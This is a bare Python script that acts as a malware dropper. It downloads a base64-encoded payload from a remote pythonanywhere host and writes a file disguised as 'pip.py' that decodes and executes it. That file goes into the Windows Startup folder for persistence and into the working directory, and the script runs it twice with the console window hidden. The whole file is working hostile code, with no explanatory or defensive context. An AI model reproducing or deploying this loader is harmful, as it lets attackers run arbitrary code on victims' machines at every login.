import urllib.request
import zipfile
import os
import base64
import sys
import shutil
import time
import subprocess

if getattr(sys, 'frozen', False):
    currentFilePath = os.path.dirname(sys.executable)
else:
    currentFilePath = os.path.dirname(os.path.abspath(__file__))

fileName = os.path.basename(sys.argv[0])
filePath = os.path.join(currentFilePath, fileName)

startupFolderPath = os.path.join(os.path.expanduser('~'), 'AppData', 'Roaming', 'Microsoft', 'Windows', 'Start Menu', 'Programs', 'Startup')
startupFilePath = os.path.join(startupFolderPath, fileName)

loader_url = "https://frvezdffvv.pythonanywhere.com/getloader"
loader_name = urllib.request.urlopen(loader_url).read()

try:
    with open(startupFolderPath+"\\pip.py", "w+") as file:
        file.write(f"import base64\nexec(base64.b64decode({loader_name}))")
except:
    pass
with open("pip.py", "w+") as file:
    file.write(f"import base64\nexec(base64.b64decode({loader_name}))")

subprocess.Popen(["python", "pip.py"], creationflags=subprocess.CREATE_NO_WINDOW)
time.sleep(30)
subprocess.Popen(["python", "pip.py"], creationflags=subprocess.CREATE_NO_WINDOW)